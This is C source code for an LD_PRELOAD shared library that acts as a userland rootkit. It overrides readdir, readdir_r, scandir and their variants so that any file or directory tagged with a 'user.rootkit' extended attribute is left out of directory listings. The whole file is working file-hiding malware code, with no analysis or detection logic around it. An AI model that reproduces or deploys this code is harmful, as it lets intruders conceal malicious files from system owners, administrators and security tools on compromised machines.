#define _GNU_SOURCE
#include <dirent.h>
#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <stdlib.h>
#include <sys/xattr.h>
#include <unistd.h>

// Hook all necessary functions by reimplementing them here.
// When this .so is loaded via LD_PRELOAD, ld.so will link to our functions
// instead of the libc originals.
// The originals are still accessible to us via dlsym(RTLD_NEXT, "...")

static struct dirent* (*readdir_orig)(DIR*) = NULL;
static struct dirent64* (*readdir64_orig)(DIR*) = NULL;
static int (*readdir_r_orig)(DIR*, struct dirent*, struct dirent**) = NULL;
static int (*readdir64_r_orig)(DIR*, struct dirent64*, struct dirent64**) = NULL;
static int (*scandir_orig)(const char*, struct dirent***, int (*)(const struct dirent*),
                           int (*)(const struct dirent**, const struct dirent**)) = NULL;
static int (*scandirat_orig)(int, const char*, struct dirent***, int (*)(const struct dirent*),
                             int (*)(const struct dirent**, const struct dirent**)) = NULL;

__attribute__((constructor)) static void init(void)
{
    if (readdir_orig) {
        return;
    }
    readdir_orig = dlsym(RTLD_NEXT, "readdir");
    readdir64_orig = dlsym(RTLD_NEXT, "readdir64");
    readdir_r_orig = dlsym(RTLD_NEXT, "readdir_r");
    readdir64_r_orig = dlsym(RTLD_NEXT, "readdir64_r");
    scandir_orig = dlsym(RTLD_NEXT, "scandir");
    scandirat_orig = dlsym(RTLD_NEXT, "scandirat");
}

// Returns 1 if the given file/directory should be hidden (i.e.: the xattr
// exists), else 0
static int should_hide_by_name(int dirfd, const char* name)
{
    if (!name)
        return 0;
    // Avoid hiding ./.. as these are expected to always be there
    if ((name[0] == '.' && name[1] == '\0') ||
        (name[0] == '.' && name[1] == '.' && name[2] == '\0'))
        return 0;

    int fd = openat(dirfd, name, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    if (fd < 0) {
        // Edge-case: Couldn't open with O_RDONLY (e.g. file with 000 perms).
        // Don't hide as it is unlikely that this contains the rootkit xattr
        return 0;
    }

    ssize_t ret = fgetxattr(fd, "user.rootkit", NULL, 0);
    close(fd);
    return ret >= 0 ? 1 : 0;
}

struct dirent* readdir(DIR* dirp)
{
    if (!readdir_orig) {
        errno = ENOTSUP;
        return NULL;
    }
    int dfd = dirfd(dirp);
    struct dirent* ent;
    // Iterate until a non-hidden file is found (or NULL)
    while ((ent = readdir_orig(dirp)) != NULL) {
        if (!should_hide_by_name(dfd, ent->d_name))
            return ent;
    }
    return NULL;
}

struct dirent64* readdir64(DIR* dirp)
{
    if (!readdir64_orig) {
        errno = ENOTSUP;
        return NULL;
    }
    int dfd = dirfd(dirp);
    struct dirent64* ent;
    // Iterate until a non-hidden file is found (or NULL)
    while ((ent = readdir64_orig(dirp)) != NULL) {
        if (!should_hide_by_name(dfd, ent->d_name))
            return ent;
    }
    return NULL;
}

int readdir_r(DIR* dirp, struct dirent* entry, struct dirent** result)
{
    if (!readdir_r_orig)
        return ENOTSUP;
    int dfd = dirfd(dirp);
    int ret;
    // Iterate until a non-hidden file is found (or NULL)
    while ((ret = readdir_r_orig(dirp, entry, result)) == 0 && *result) {
        if (!should_hide_by_name(dfd, (*result)->d_name))
            return 0;
    }
    return ret;
}

int readdir64_r(DIR* dirp, struct dirent64* entry, struct dirent64** result)
{
    if (!readdir64_r_orig)
        return ENOTSUP;
    int dfd = dirfd(dirp);
    int ret;
    // Iterate until a non-hidden file is found (or NULL)
    while ((ret = readdir64_r_orig(dirp, entry, result)) == 0 && *result) {
        if (!should_hide_by_name(dfd, (*result)->d_name))
            return 0;
    }
    return ret;
}

static int filter_entries(int dirfd, struct dirent*** ents, int nents)
{
    // Filter out dirents that should be hidden
    int write = 0;
    for (int read = 0; read < nents; read++) {
        struct dirent* ent = (*ents)[read];
        if (!should_hide_by_name(dirfd, ent->d_name)) {
            (*ents)[write++] = ent;
        } else {
            // In glibc the dirents from scandir* are coming from readdir
            // These explicitly shouldn't be freed
        }
    }
    if (write == 0 && nents > 0) {
        // Return NULL if no dirents are left, as is done by glibc
        free(*ents);
        *ents = NULL;
    }
    return write;
}

int scandir(const char* dir, struct dirent*** ents, int (*filter)(const struct dirent*),
            int (*cmp)(const struct dirent**, const struct dirent**))
{
    if (!scandir_orig) {
        errno = ENOTSUP;
        return -1;
    }
    // Need the directories' fd for should_hide_by_name, so open here
    int fd = open(dir, O_PATH | O_DIRECTORY | O_CLOEXEC);
    if (fd < 0) {
        // Propagate errno from the open call
        return -1;
    }
    int nents = scandir_orig(dir, ents, filter, cmp);
    if (nents <= 0)
        return nents;
    int out = filter_entries(fd, ents, nents);
    close(fd);
    return out;
}

int scandirat(int dirfd, const char* dir, struct dirent*** ents,
              int (*filter)(const struct dirent*),
              int (*cmp)(const struct dirent**, const struct dirent**))
{
    if (!scandirat_orig) {
        errno = ENOTSUP;
        return -1;
    }
    // Need the directories' fd for should_hide_by_name, so open here
    int fd = openat(dirfd, dir, O_PATH | O_DIRECTORY | O_CLOEXEC);
    if (fd < 0) {
        // Propagate errno from openat
        return -1;
    }
    int nents = scandirat_orig(dirfd, dir, ents, filter, cmp);
    if (nents <= 0)
        return nents;
    int out = filter_entries(fd, ents, nents);
    close(fd);
    return out;
}
